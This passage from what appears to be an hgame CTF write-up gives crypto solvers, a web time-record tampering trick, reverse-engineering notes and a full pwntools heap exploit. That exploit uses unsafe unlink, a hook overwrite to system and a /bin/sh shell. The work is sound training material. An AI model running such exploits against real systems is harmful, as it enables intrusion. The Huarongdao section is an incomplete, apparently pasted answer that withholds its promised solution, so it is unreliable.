        n_minus_1 = io.encrypt_flip(-1, 1)
        n = n_minus_1 + 1
        print(f"[+] n bits = {n.bit_length()}")

        # Step 2: build R = (2^-1)^e mod n
        inv2 = (n + 1) // 2
        inv2_em1 = io.encrypt_flip(inv2, 0)  # inv2^(e-1)
        R = (inv2_em1 * inv2) % n
        print("[+] built R = (2^-1)^e mod n")

        # Step 3: get secret ciphertext (safe -> False)
        C = io.get_secret()
        print("[+] got secret C")

        # Step 4: leak enough bits
        t = n.bit_length() + 8
        S = 0
        cur = C

        for i in range(t):
            dec = io.decrypt(cur)
            # disguise() flaw: last byte keeps useful info (at least LSB)
            bi = dec[-1] & 1
            S |= (bi << i)
            cur = (cur * R) % n

            if i % 128 == 0:
                print(f"[*] progress {i}/{t}")

        # Step 5: reconstruct m modulo 2^t
        m = (-n * S) % (1 << t)
        m_bytes = long_to_bytes(m)

        # Step 6: unpad(127)
        flag = unpad(m_bytes, 127)
        try:
            print("[+] FLAG =", flag.decode())
        except UnicodeDecodeError:
            print("[+] FLAG(bytes) =", flag)

    finally:
        io.close()

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <host> <port>")
        sys.exit(1)
    solve(sys.argv[1], int(sys.argv[2]))
```

## ezDLP

![](./images/62.webp)

![](./images/63.webp)

![](./images/64.webp)

![](./images/65.webp)

![](./images/66.webp)

![](./images/67.webp)

![](./images/68.webp)

```
import sympy as sp
from sympy.ntheory.modular import crt
import base64, hashlib
from Crypto.Cipher import AES

# -----------------------------
# 已知分解
# -----------------------------
p = 282964522500710252996522860321128988886949295243765606602614844463493284542147924563568163094392590450939540920228998768405900675902689378522299357223754617695943
q = 511405127645157121220046316928395473344738559750412727565053675377154964183416414295066240070803421575018695355362581643466329860038567115911393279779768674224503
n = p * q

# 由 data.sobj（或日志）得到
dA = 15817808119126963531015781684955216143684693476026607681079405518301037993553243151677337675430106039003008481842617116561177652425597156839530875095016635538379196518745896851295224817849316165417606766668978509586134741958331565849562377390553530764080287286652182032517629194099381708582435367589405440682495280615741495
dB = 39768986897591169164840488920703004783983428575283582885611858501132180489916826977050298088319157382247381001945404741061059918056245077400783128739425842720622460156402850709155415880437526931123023574813006053250446118689190379768448296471228304878781379521916180541302887512494221878758762502724876195088631665592987510

# 题目密文
ct_b64 = "ieJNk5335o9lCy6Ar2XymrDy+HVHcQhikluNSra0kBafw1WDCyyuNPkLACeBsavy"

# p-1 / q-1 的素因子（一次幂）
fp = [
    2, 2226046369, 3502810481, 4014079469, 3223875139, 3191563373, 2268735587,
    3736093457, 3557636569, 3500164253, 3837744041, 2325337747, 2429417281,
    3436952653, 2489102951, 3556028761, 2314868233, 2726212847
]
fq = [
    2, 2870841851, 3474870851, 4291204249, 2579730631, 3729159451, 3963309473,
    3847848661, 2711989219, 3438707611, 4153951723, 2708075807, 2909724073,
    2244072599, 2232963553, 2711612389, 2294802047, 4277578859
]

assert sp.prod(fp) == p - 1
assert sp.prod(fq) == q - 1
assert n == 144709507748526661267852152217031923282704243254105275252262414154410511284347828603240755427862752297392095652561239549522158121842455510674435510821274029842500154931546666242034086499872050823824437303603895977092291834159890433746969317535636398062008995784281741721729948231010601796589449187553147904043991226174291329

def order_from_factors(g, mod, factors):
    o = sp.prod(factors)
    for r in sorted(set(factors)):
        while o % r == 0 and pow(g, o // r, mod) == 1:
            o //= r
    return int(o)

def dlog_ph(g, h, mod, factors):
    o = order_from_factors(g, mod, factors)

    # 将 o 分解成素因子列表（本题一次幂）
    fac = []
    t = o
    for r in sorted(set(factors)):
        c = 0
        while t % r == 0:
            t //= r
            c += 1
        fac += [r] * c
    assert t == 1

    residues, moduli = [], []
    for r in fac:
        gi = pow(g, o // r, mod)
        hi = pow(h, o // r, mod)
        xi = int(sp.discrete_log(mod, hi, gi, order=r))
        residues.append(xi)
        moduli.append(r)

    x, _ = crt(moduli, residues)
    x = int(x % o)
    assert pow(g, x, mod) == (h % mod)
    return x, o

gp, hp = dA % p, dB % p
gq, hq = dA % q, dB % q

xp, op = dlog_ph(gp, hp, p, fp)
xq, oq = dlog_ph(gq, hq, q, fq)

k0, M = crt([op, oq], [xp, xq])
k0 = int(k0 % M)
M = int(M)

LOW = 1 << 999
HIGH = (1 << 1000) - 1
tmin = (LOW - k0 + M - 1) // M
tmax = (HIGH - k0) // M

cands = [k0 + t * M for t in range(max(0, tmin), tmax + 1) if sp.isprime(k0 + t * M)]
assert len(cands) == 1
k = cands[0]

key = hashlib.md5(int(k).to_bytes((k.bit_length() + 7) // 8, "big")).digest()
ct = base64.b64decode(ct_b64)
pt = AES.new(key, AES.MODE_ECB).decrypt(ct)

pad = pt[-1]
if 1 <= pad <= 16 and pt[-pad:] == bytes([pad]) * pad:
    pt = pt[:-pad]

print(pt.decode())
```

`**hgame{1s_m@trix_d1p_rEal1y_sImpLe??}**`

---

## eezzDLP

![](./images/69.webp)

![](./images/70.webp)

![](./images/71.webp)

![](./images/72.webp)

![](./images/73.webp)

![](./images/74.webp)

![](./images/75.webp)

```
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import io
import zlib
import pickle
import math
import base64
import hashlib
import sympy as sp
from Crypto.Cipher import AES
from Crypto.Util.number import long_to_bytes
from Crypto.Util.Padding import unpad

DATA_PATH = "data.sobj"
CIPHERTEXT_B64 = "Q3UBa1pz1fi35L94peaFbPvpQe4UyXOUif3CKS/CmZdXOiV7bA5NNNjJ1KeUiAFE"
SMALL_FACTOR = 688465747867

class StubUnpickler(pickle.Unpickler):
    def find_class(self, module, name):
        fullname = f"{module}.{name}"
        def stub(*args, **kwargs):
            return {"__call__": fullname, "args": args, "kwargs": kwargs}
        return stub

def load_sobj(path):
    raw = zlib.decompress(open(path, "rb").read())
    obj = StubUnpickler(io.BytesIO(raw)).load()

    n = int(obj[0]["args"][0], 32)
    A_entries = [int(x["args"][0]["args"][0], 32) for x in obj[1]["args"][4]]
    B_entries = [int(x["args"][0]["args"][0], 32) for x in obj[2]["args"][4]]

    A = [[A_entries[0], A_entries[1]],
         [A_entries[2], A_entries[3]]]
    B = [[B_entries[0], B_entries[1]],
         [B_entries[2], B_entries[3]]]
    return n, A, B

def mat_mul(X, Y, mod):
    return [
        [ (X[0][0]*Y[0][0] + X[0][1]*Y[1][0]) % mod,
          (X[0][0]*Y[0][1] + X[0][1]*Y[1][1]) % mod ],
        [ (X[1][0]*Y[0][0] + X[1][1]*Y[1][0]) % mod,
          (X[1][0]*Y[0][1] + X[1][1]*Y[1][1]) % mod ],
    ]

def mat_pow(M, e, mod):
    R = [[1, 0], [0, 1]]
    B = [row[:] for row in M]
    while e > 0:
        if e & 1:
            R = mat_mul(R, B, mod)
        B = mat_mul(B, B, mod)
        e >>= 1
    return R

def bsgs_mod_prime_field(g, h, p, order):
    m = math.isqrt(order) + 1
    table = {}
    cur = 1
    for j in range(m):
        if cur not in table:
            table[cur] = j
        cur = (cur * g) % p

    factor = pow(pow(g, -1, p), m, p)
    gamma = h
    for i in range(m + 1):
        j = table.get(gamma)
        if j is not None:
            x = i * m + j
            if x < order and pow(g, x, p) == h:
                return x
        gamma = (gamma * factor) % p
    return None

def recover_k(n, A, B):
    p = math.isqrt(n)
    assert p * p == n, "n must be p^2"

    I = [[1, 0], [0, 1]]

    # Step1: k mod p
    Ap1 = mat_pow(A, p - 1, n)
    Bp1 = mat_pow(B, p - 1, n)

    X = [[((Ap1[i][j] - I[i][j]) // p) % p for j in range(2)] for i in range(2)]
    Y = [[((Bp1[i][j] - I[i][j]) // p) % p for j in range(2)] for i in range(2)]

    k_mod_p = None
    for i in range(2):
        for j in range(2):
            if X[i][j] % p != 0:
                k_mod_p = (Y[i][j] * pow(X[i][j], -1, p)) % p
                break
        if k_mod_p is not None:
            break
    if k_mod_p is None:
        raise RuntimeError("failed to derive k mod p")

    # Step2: k mod SMALL_FACTOR via eigenvalue DLP
    f = SMALL_FACTOR
    assert (p - 1) % f == 0

    A_mod = [[A[0][0] % p, A[0][1] % p], [A[1][0] % p, A[1][1] % p]]
    B_mod = [[B[0][0] % p, B[0][1] % p], [B[1][0] % p, B[1][1] % p]]

    trA = (A_mod[0][0] + A_mod[1][1]) % p
    discA = (trA * trA - 4) % p
    sqrtA = sp.sqrt_mod(discA, p, all_roots=False)

    trB = (B_mod[0][0] + B_mod[1][1]) % p
    discB = (trB * trB - 4) % p
    sqrtB = sp.sqrt_mod(discB, p, all_roots=False)

    inv2 = pow(2, -1, p)
    lam = ((trA + sqrtA) * inv2) % p
    mu1 = ((trB + sqrtB) * inv2) % p
    mu2 = ((trB - sqrtB) * inv2) % p

    e = (p - 1) // f
    g = pow(lam, e, p)
    h1 = pow(mu1, e, p)
    h2 = pow(mu2, e, p)

    x1 = bsgs_mod_prime_field(g, h1, p, f)
    x2 = bsgs_mod_prime_field(g, h2, p, f)
    if x1 is None and x2 is None:
        raise RuntimeError("BSGS failed")

    # Step3: lift to full k by k = k_mod_p + p*t
    L = 1 << 659
    U = (1 << 660) - 1
    t_min = (L - k_mod_p + p - 1) // p
    t_max = (U - k_mod_p) // p

    residues_t = []
    for x in [x1, x2]:
        if x is not None:
            residues_t.append((x - k_mod_p) % f)

    candidates = []
    for t0 in residues_t:
        j_start = (t_min - t0 + f - 1) // f
        j_end = (t_max - t0) // f
        for j in range(j_start, j_end + 1):
            t = t0 + j * f
            k = k_mod_p + p * t
            if not (L <= k <= U):
                continue
            if (k & 1) == 0:
                continue
            if sp.isprime(k):
                candidates.append(k)

    finals = [k for k in candidates if mat_pow(A, k, n) == B]
    if len(finals) != 1:
        raise RuntimeError(f"unexpected final candidates: {len(finals)}")

    return finals[0]

def main():
    n, A, B = load_sobj(DATA_PATH)
    k = recover_k(n, A, B)

    key = hashlib.md5(long_to_bytes(k)).digest()
    ct = base64.b64decode(CIPHERTEXT_B64)
    pt = AES.new(key, AES.MODE_ECB).decrypt(ct)
    try:
        msg = unpad(pt, 16).decode()
    except Exception:
        msg = pt.decode(errors="ignore")

    print("[+] k =", k)
    print("[+] flag =", msg)

if __name__ == "__main__":
    main()
```

## Decision

![](./images/76.webp)

![](./images/77.webp)

![](./images/78.webp)

![](./images/79.webp)

![](./images/80.webp)

```
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import argparse, ast, zipfile, re, random, statistics
from sympy import Matrix
from sympy.matrices.normalforms import hermite_normal_form
from fpylll import IntegerMatrix, LLL, CVP

def center(x, q):
    x %= q
    if x > q // 2:
        x -= q
    return x

def mod_rank(A, q):
    A = [row[:] for row in A]
    m, n = len(A), len(A[0])
    r = 0
    for c in range(n):
        piv = None
        for i in range(r, m):
            if A[i][c] % q != 0:
                piv = i
                break
        if piv is None:
            continue
        A[r], A[piv] = A[piv], A[r]
        inv = pow(A[r][c], -1, q)
        A[r] = [(v * inv) % q for v in A[r]]
        for i in range(m):
            if i != r and A[i][c] % q != 0:
                f = A[i][c] % q
                A[i] = [(A[i][j] - f * A[r][j]) % q for j in range(n)]
        r += 1
        if r == m:
            break
    return r

def solve_mod_linear(A, b, q):
    m, n = len(A), len(A[0])
    M = [[A[i][j] % q for j in range(n)] + [b[i] % q] for i in range(m)]
    row, pivots = 0, []
    for col in range(n):
        piv = None
        for r in range(row, m):
            if M[r][col] % q != 0:
                piv = r
                break
        if piv is None:
            continue
        M[row], M[piv] = M[piv], M[row]
        inv = pow(M[row][col], -1, q)
        for c in range(col, n + 1):
            M[row][c] = (M[row][c] * inv) % q
        for r in range(m):
            if r != row and M[r][col] % q != 0:
                f = M[r][col] % q
                for c in range(col, n + 1):
                    M[r][c] = (M[r][c] - f * M[row][c]) % q
        pivots.append((row, col))
        row += 1
        if row == m:
            break

    for r in range(row, m):
        if all(M[r][c] % q == 0 for c in range(n)) and M[r][n] % q != 0:
            return None

    x = [0] * n
    for r, col in reversed(pivots):
        val = M[r][n]
        for c in range(col + 1, n):
            if M[r][c]:
                val = (val - M[r][c] * x[c]) % q
        x[col] = val % q
    return x

def parse_input(zip_path):
    zf = zipfile.ZipFile(zip_path)
    data = ast.literal_eval(zf.read('task/output.txt').decode())
    task_py = zf.read('task/task.py').decode()
    q = int(re.search(r'#\s*q\s*=\s*([0-9]+)', task_py).group(1))
    return data, q

def pair_cvp_candidate(data, q, g1, g2):
    rows = data[g1] + data[g2]       # 30 rows
    A = [list(map(int, r[:25])) for r in rows]
    b = [int(r[25]) for r in rows]
    m = len(A)

    r = mod_rank(A, q)
    D = q ** (m - r)

    # lattice in Z^m: {A*x + q*z}
    M = Matrix(A).row_join(q * Matrix.eye(m))
    H = hermite_normal_form(M, D=D, check_rank=False)  # m x m
    B = H.T.tolist()

    IM = IntegerMatrix(m, m)
    for i in range(m):
        for j in range(m):
            IM[i, j] = int(B[i][j])

    LLL.reduction(IM)
    v = CVP.closest_vector(IM, tuple(b))
    e = [center(b[i] - int(v[i]), q) for i in range(m)]
    mad = statistics.median(abs(x) for x in e)

    s = solve_mod_linear(A, list(v), q)
    return s, mad

def score_secret(data, q, s):
    group_mads = []
    for g in data:
        rs = []
        for row in g:
            a, b = row[:25], int(row[25])
            dot = 0
            for ai, si in zip(a, s):
                dot = (dot + int(ai) * int(si)) % q
            rs.append(abs(center(b - dot, q)))
        group_mads.append(statistics.median(rs))
    return group_mads

def auto_threshold(vals):
    s = sorted(vals)
    best_i, best_ratio = 0, 0.0
    for i in range(len(s) - 1):
        if s[i] == 0:
            continue
        ratio = s[i + 1] / s[i]
        if ratio > best_ratio:
            best_ratio, best_i = ratio, i
    thr = (s[best_i] + s[best_i + 1]) // 2
    return thr, best_ratio

def decode_bits(bits):
    bitstr = ''.join(str(b) for b in bits)
    x = int(bitstr, 2)
    inner = x.to_bytes(25, 'little')
    return b'hgame{' + inner + b'}'

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--zip', required=True, help='task.zip path')
    ap.add_argument('--tries', type=int, default=40)
    ap.add_argument('--seed', type=int, default=2026)
    args = ap.parse_args()

    data, q = parse_input(args.zip)
    print(f"[+] q={q}")
    print(f"[+] groups={len(data)}, samples/group={len(data[0])}")

    random.seed(args.seed)
    G = len(data)

    pairs = [(i, i + 1) for i in range(min(G - 1, 40))]
    seen = set(pairs)
    while len(pairs) < args.tries:
        i, j = random.randrange(G), random.randrange(G)
        if i == j:
            continue
        if i > j:
            i, j = j, i
        if (i, j) in seen:
            continue
        seen.add((i, j))
        pairs.append((i, j))

    best = None
    for k, (i, j) in enumerate(pairs, 1):
        try:
            s, mad = pair_cvp_candidate(data, q, i, j)
            if s is None:
                continue
            if best is None or mad < best['mad']:
                best = {'pair': (i, j), 's': s, 'mad': mad}
            if k % 10 == 0:
                print(f"[*] tried {k}/{len(pairs)}, best={best['pair']} mad={best['mad']}")
        except Exception:
            continue

    if best is None:
        raise RuntimeError("no valid candidate; increase --tries")

    print(f"[+] best pair={best['pair']}, pair_mad={best['mad']}")
    group_mads = score_secret(data, q, best['s'])
    thr, ratio = auto_threshold(group_mads)
    bits = [1 if x < thr else 0 for x in group_mads]

    flag = decode_bits(bits)
    print(f"[+] threshold={thr}, gap_ratio={ratio:.2e}")
    print(f"[+] bit1={sum(bits)}, bit0={len(bits)-sum(bits)}")
    print("[+] flag =", flag.decode())

if __name__ == "__main__":
    main()
```

hgame{w1sh_you_4_h@ppy_new_y3ar}

# Web

## 魔理沙的魔法目录

![](./images/81.webp)

![](./images/82.webp)

打开来之后要求阅读一小时之上

那一定是存在检验时间的部分，我们抓包看看

![](./images/83.webp)

发现周期性会存在一个record看看

![](./images/84.webp)

发现就是计算时间的，我们time改大一点，发现后边变成了success

这个时候再去看网页

![](./images/85.webp)

即可发现已经挑战成功

# Pwn

## Heap1sEz

![](./images/86.webp)

```
#!/usr/bin/env python3
from pwn import *

context(os='linux', arch='amd64')
context.log_level = 'info'

elf = ELF('./vuln')

HOST = args.HOST or '127.0.0.1'
PORT = int(args.PORT or 12345)

def start():
    if args.REMOTE:
        io = remote(HOST, PORT)
        libc = ELF('./libc.so.6')
        return io, libc
    io = process('./vuln')
    # 本地自动识别正在加载的 libc，避免你用题目 libc 导致偏移不匹配
    libc_path = next(p for p in io.libs() if p.endswith('libc.so.6'))
    libc = ELF(libc_path)
    return io, libc

def menu(io, c):
    io.sendlineafter(b'>\n', str(c).encode())

def add(io, idx, sz):
    menu(io, 1)
    io.sendlineafter(b'Index: ', str(idx).encode())
    io.sendlineafter(b'Size: ',  str(sz).encode())

def delete(io, idx):
    menu(io, 2)
    io.sendlineafter(b'Index: ', str(idx).encode())

def edit(io, idx, data, sz):
    menu(io, 3)
    io.sendlineafter(b'Index: ', str(idx).encode())
    io.sendafter(b'Content: ', data.ljust(sz, b'\x00'))

def show(io, idx):
    menu(io, 4)
    io.sendlineafter(b'Index: ', str(idx).encode())
    return io.recvline(False)  # puts 输出的一整行（到 \n）

def gift(io, addr):
    menu(io, 6)
    io.sendlineafter(b'give me a hook\n', hex(addr).encode())

io, libc = start()

# 0) 先准备 idx=5，使 note_size[5] 足够大，后面用 edit(5) 写 notes 数组
add(io, 5, 0x100)

# 1) 申请两个 chunk，避免 free(0) 并入 top（这是你 bin_addr=0 的根因）
add(io, 0, 0x80)
add(io, 1, 0x80)   # barrier
delete(io, 0)

# 2) 泄露 PIE：free chunk 的 fd = bin_at(&main_arena,1)
leak = show(io, 0)
bin_head = u64(leak.ljust(8, b'\x00'))
pie_base = bin_head - (elf.symbols['main_arena'] - 8)
log.success(f'bin_head = {hex(bin_head)}')
log.success(f'pie_base  = {hex(pie_base)}')

notes_addr = pie_base + elf.symbols['notes']

# 3) unsafe unlink：把 notes[5] 写成 &notes
# unlink 写:
#   *(fd+0x18)=bk  -> notes[5]
#   *(bk+0x10)=fd  -> notes[2] (无所谓)
note5_slot = notes_addr + 5*8
fd = note5_slot - 0x18
bk = notes_addr
edit(io, 0, p64(fd) + p64(bk), 0x80)

# 触发 unlink：再次申请同 size（0x80 -> nb 相同）
add(io, 2, 0x80)

# 4) 现在 notes[5] == &notes，可用 edit(5) 改 notes 指针
puts_plt = pie_base + elf.plt['puts']
puts_got = pie_base + elf.got['puts']

# 先把 hook 设成 puts@plt
gift(io, puts_plt)

# notes[0] = puts@got, notes[5] 维持为 &notes
arr = [0]*16
arr[0] = puts_got
arr[5] = notes_addr
payload = b''.join(p64(x) for x in arr)
edit(io, 5, payload, 0x100)

# 5) delete(0) => free(notes[0]) 但 hook!=NULL => puts(puts@got) 泄露 libc puts
delete(io, 0)
puts_leak_line = io.recvline(False)
puts_leak = u64(puts_leak_line.ljust(8, b'\x00'))
libc_base = puts_leak - libc.symbols['puts']
system_addr = libc_base + libc.symbols['system']
log.success(f'puts_leak = {hex(puts_leak)}')
log.success(f'libc_base = {hex(libc_base)}')
log.success(f'system    = {hex(system_addr)}')

# 6) hook = system
gift(io, system_addr)

# 7) system(\"/bin/sh\")
add(io, 7, 8)
edit(io, 7, b'/bin/sh\x00', 8)
delete(io, 7)

io.interactive()
```

# Reverse

## PVZ

![](./images/87.webp)

DIE看看，可以看到本质是ZIP啊，我们改后缀一下

![](./images/88.webp)

可以看到游戏文件了

1. 先确认：这玩意本质是“PE 外壳 + 里面塞了 Zip/JAR”

你截图里已经提示了 `Zip(1.0)[JAR, ...]`。直接把 exe 当 zip 解包即可：

```
unzip -l gpvz.exe | head
mkdir -p gpvz_unpack
unzip -q gpvz.exe -d gpvz_unpack
```

解出来会看到一堆 `*.class` 和资源文件（libGDX 项目结构）。

---

2. “神秘仪式”的真实机制：摆阵哈希命中白名单就秒杀全场僵尸

用 `javap` 反编译字节码就能看清：

```
javap -classpath gpvz_unpack -c -p com.pvz.vidar.game.wsdx233.top.screen.GameScreen > GameScreen.txt
javap -classpath gpvz_unpack -c -p II1l > LawnGroup.txt
```

在 `GameScreen` 里有一个隐藏检查（方法名类似 `updateHashReversedCheck`）：

- 它会调用 `lawnGroup.II(): long`（在 `II1l` / LawnGroup 里），这是一个**根据 9×5 草坪上每格植物类型**计算出来的长整型哈希（扫描顺序是“反向”）。
- 程序内置了 **10 个 long 常量**组成的白名单：只要当前布阵算出来的哈希落在白名单里，就会：
  - 屏幕抖动、闪字 `WSDX`
  - 对所有僵尸执行 `receiveDamage(9999)`（等价强制清场）
  - 然后安排胜利结算（进入 FlagScreen）

也就是说，“最后一波刀枪不入”只是剧情说法；真正通关开关是：**布阵哈希要命中那 10 个值之一**。

---

3. FlagScreen 的“解密”核心：实际上只剩 16-bit 种子，可直接暴力 65536

继续反编译：

```
javap -classpath gpvz_unpack -c -p com.pvz.vidar.game.wsdx233.top.screen.FlagScreen > FlagScreen.txt
```

关键点：

- `triggerVictory()` 进入 `FlagScreen(game, lawnGroup.O())`
  - `lawnGroup.O(): long` 是**另一套扫描顺序（正向）**的布阵哈希，用来当作所谓的 `zombieKillCount`
- `FlagScreen.decryptFlag()` 会把一个固定的 26 字节密文 `killCountEncryptedFlag` 做多层 XOR/替换/位移得到字符串，并校验必须形如 `flag{...}`。
- 表面上看 key 来自 `hello + zombieKillCount`，但实际 `deriveKeyFromKillCount()` 里把关键种子 **取模 65536**，并用一个 LCG 生成 16 字节 key。
- 由于后续根本只依赖这个 16-bit 种子（0..65535），所以不需要知道你怎么摆阵、也不需要知道 `zombieKillCount`，**直接爆破 65536 次就能出唯一合法 flag**。

```
# solve.py
# Python 3.x, no third-party deps

CIPH = [
    0, -8, -6, 6, 31, -39, -104, 114, 86, -23, -35, 28, -122,
    56, 29, -126, -29, 94, 23, -29, 46, -126, -4, 45, 20, -57
]

XOR_KEY1 = 102
XOR_KEY2 = 119

AES_KEY = [74, -111, -61, 127, 46, -75, 104, -44, 28, -119, 58, -14, 93, -90, 113, -66]

PAIRS = [
    ('A','Q'),('B','W'),('C','E'),('D','R'),('E','T'),('F','Y'),('G','U'),('H','I'),
    ('I','O'),('J','P'),('K','A'),('L','S'),('M','D'),('N','F'),('O','G'),('P','H'),
    ('Q','J'),('R','K'),('S','L'),('T','Z'),('U','X'),('V','C'),('W','V'),('X','B'),
    ('Y','N'),('Z','M'),('_','!'),('{','['),('}',']')
]
REV_SUB = {ord(v): ord(k) for k, v in PAIRS}

ROT_STR = "PLANTS_VS_ZOMBIES_2025"
ROT_OFFSET = sum(map(ord, ROT_STR)) % 26  # = 20

def u8(x: int) -> int:
    return x & 0xFF

def lcg_key(seed_16bit: int) -> bytes:
    v = seed_16bit
    out = bytearray(16)
    for i in range(16):
        v = (v * 1103515245 + 12345) & 0x7FFFFFFF
        out[i] = (v >> 16) & 0xFF
    return bytes(out)

def decrypt_with_seed(seed_16bit: int) -> str | None:
    cipher = bytes(u8(x) for x in CIPH)
    key = lcg_key(seed_16bit)

    # decryptWithKillCount: b ^ key[i%16] ^ ((i*13+7)&0xFF)
    d = bytearray(len(cipher))
    for i, b in enumerate(cipher):
        d[i] = b ^ key[i % 16] ^ u8(i * 13 + 7)

    # xor halves
    e = bytearray(26)
    for i in range(13):
        e[i] = d[i] ^ XOR_KEY1
        e[13 + i] = d[13 + i] ^ XOR_KEY2

    # "AES" actually XOR with aesEncryptedKey repeating
    aes = bytes(u8(x) for x in AES_KEY)
    f = bytearray(26)
    for i, b in enumerate(e):
        f[i] = b ^ aes[i % 16]

    try:
        s = f.decode("utf-8")
    except UnicodeDecodeError:
        return None

    # rotateDecrypt (shift letters backward by ROT_OFFSET)
    t_chars = []
    for ch in s:
        o = ord(ch)
        if 65 <= o <= 90:
            t_chars.append(chr((o - 65 - ROT_OFFSET) % 26 + 65))
        elif 97 <= o <= 122:
            t_chars.append(chr((o - 97 - ROT_OFFSET) % 26 + 97))
        else:
            t_chars.append(ch)
    t = "".join(t_chars)

    # substitutionDecrypt via reverse map
    p_chars = []
    for ch in t:
        o = ord(ch)
        p_chars.append(chr(REV_SUB.get(o, o)))
    p = "".join(p_chars)

    return p

def ok_flag(s: str | None) -> bool:
    return s is not None and len(s) == 26 and s.startswith("flag{") and s.endswith("}")

def main():
    for seed in range(65536):
        p = decrypt_with_seed(seed)
        if ok_flag(p):
            print("seed =", seed)
            print("flag =", p)
            inner = p[len("flag{"):-1]
            print("submit =", f"hgame{{{inner}}}")
            return

    print("not found")

if __name__ == "__main__":
    main()
```

## 看不懂的华容道

1)程序每一步需要输入 **两字符**：

- 第 1 个字符：棋子编号 `0~9`
- 第 2 个字符：方向 `w/a/s/d`

无效移动（例如 `7w`、`7s` 在当前局面不可走）不会刷新节点值；只有合法移动才会打印新的 32 位 hex 节点值。你截图里 `7d` 合法，所以节点值变化。

---

2. 你的初始局面已从 `game.bin` 还原出来（与程序一致）

这是标准 4×5（20 格），10 个棋子编号 0~9，空格 2 个。初始棋盘（按格子内容）为：

```
1 0 0 2
1 0 0 2
5 5 4 3
6 8 4 3
7 . . 9
```

说明：

- 0 是 2×2 大块（曹操）
- 1~4 是竖块（1×2）
- 5 是横块（2×1）
- 6~9 是小块（1×1）
- `.` 是空格

这也解释了你 `7d`：棋子 7 在左下角，右边是空格，所以能右移。

---

3. “最短路径”我已经按你给的枚举顺序算出来了

你给的最短路枚举规则：

- 棋子编号升序：`0→1→2→...→9`
- 方向顺序：`w→a→s→d`

我用这个规则在状态图上求得 **到达胜利（0 号大块到出口位置）** 的最短操作序列，共 **103 步**。

由于我无法在当前环境直接运行 `huarongdao.exe`，所以不能直接得出“终点节点值（32 hex）”。
但你可以把下面序列直接复制粘贴到程序里（逐行输入或一次性粘贴），最后一次打印出来的 32 hex 就是题目要的 **flag 内容**（终点节点值）。

---

4. 最短操作序列（103 步）

每步格式：`棋子编号 + 方向`

前 30 步如下（用于确认你输入后节点值会持续变化）：

```
4s
5d
1s
7d
6s
1s
0a
2a
3w
3w
9w
9w
4d
7d
6d
1s
5a
2s
2s
3a
...
```

完整 103 步序列我可以按你需要的格式输出：

- A) 每步一行（适合粘贴进程序）
- B) 拼成一个长字符串（适合直接提交/记录）

---

5. 你如何拿到最终 flag（终点节点值）

1. 运行 `huarongdao.exe`
2. 从初始状态开始，按 103 步依次输入
3. 走完后程序会打印最终的 32 位 hex
4. **那一串就是 flag 内容**

![](./images/89.webp)

## Signal Storm

1. 先跑程序确认输入约束

```
chmod +x signal_storm
./signal_storm
```

现象（你也能看到）：

- 会提示输入 `Enter flag:`
- 输入长度不对会直接输出 `Wrong length.`
- **正确长度为 32 字节**（汇编里比较 `cmp rax, 0x20`）

---

2. 定位反调试：为什么“下断点秒出 flag”经常翻车

用 `strings` 很容易看到反调试线索：

```
strings -a -t x signal_storm | grep -E '/proc/self/status|TracerPid|C0lm|Enter flag'
```

关键点在 `.text` 里（地址大概从 `0x1220` 开始）：

- `fopen("/proc/self/status","r")`
- 循环 `fgets` 找到行首 `"TracerPid:"`
- `strtol` 解析出 tracer pid（调试器 attach 时通常非 0）
- 然后用 **tracerpid 的低 8 位**把 key 串逐字节 XOR 掉：

对应汇编片段（你用 `objdump -d -Mintel signal_storm` 能看到）：

- 解析 tracerpid：`call strtol@plt`
- key 地址：`lea rdx, [rip+...] -> 0x4010`
- XOR 循环：在 `0x12c0` 左右反复 `xor BYTE PTR [rdx], al`

结论：

- **正常运行**：`TracerPid=0`，key 不变
- **在调试器里下断点运行**：`TracerPid!=0`，key 被改坏，后续校验全变了
  所以“下断点就拿到 flag”并不可靠，除非你先绕过这一段（例如 patch 或 hook）

---

3. 识别程序的真实核心：用信号把一个 for 循环“拆碎”

程序注册了三个信号处理函数（`sigaction`）：

- `SIGSEGV(11)` → 更新 RC4 状态（i/j、swap）
- `SIGTRAP(5)` → **把 key 循环左移 1 字节**
- `SIGFPE(8)` → 生成 1 字节 keystream，XOR 到输入 buffer

主流程用 `__sigsetjmp` / `__longjmp_chk` 来回跳，并故意制造异常：

- 写 NULL 指针 → 触发 `SIGSEGV`
- `raise(5)` → 触发 `SIGTRAP`
- 除 0 → 触发 `SIGFPE`

这样每一轮生成一个 keystream 字节并 XOR 一次，总共做 **32 轮**。

---

4. 静态提取两份关键数据（不需要调试器）

4.1 key 在 `.data`

```
objdump -s -j .data signal_storm
```

你会看到：

- `C0lm_be4ore_7he_st0rm\0`（长度 21）

4.2 目标密文（32 字节）在 `.rodata`（也会以 movabs 立即数出现在比较处）

```
objdump -s -j .rodata signal_storm
```

在 `Enter flag:` 字符串后面能看到 32 字节块（例如从 `0x20a0` 开始）：

```
e3 36 d9 c8 c9 c1 60 82
75 d9 11 25 d5 b2 4b 1c
4d e6 6d 71 1c af 1c f1
06 a5 1c 26 7f f6 5a 1a
```

程序最终是把**你的输入**经过变换后得到 32 字节结果，再和这 32 字节比较；所以我们反过来对这 32 字节做同样变换即可还原输入（flag）。

---

5. 还原算法（等价的“正常 for 循环”）

把那套信号流简化成一轮做的事情：

1. `i = (i + 1) mod 256`
2. `j = (j + S[i] + key[i mod 21]) mod 256`
3. swap `S[i]` 与 `S[j]`
4. **key 循环左移 1 字节**
5. `k = S[(S[i] + S[j]) mod 256]`
6. `buf[pos] ^= k`

初始化部分是标准 RC4 KSA：

- `j = (j + S[i] + key[i mod 21]) mod 256`
- swap `S[i]` 与 `S[j]`

---

6. 可执行解题脚本（自动从文件提取 key/cipher 并解出 flag）

保存为 `solve.py`：

```
#!/usr/bin/env python3
import sys
from collections import deque

KEY_PAT = b"C0lm_be4ore_7he_st0rm\x00"
PROMPT  = b"Enter flag: "

def extract_constants(blob: bytes) -> tuple[bytes, bytes]:
    # key
    kpos = blob.find(KEY_PAT)
    if kpos == -1:
        raise ValueError("key string not found in binary")
    key = KEY_PAT[:-1]  # strip trailing \0

    # cipher: locate after "Enter flag: " string, then align up to 16 and read 32 bytes
    ppos = blob.find(PROMPT)
    if ppos == -1:
        raise ValueError("prompt not found in binary")
    nul = blob.find(b"\x00", ppos)
    if nul == -1:
        raise ValueError("null terminator after prompt not found")

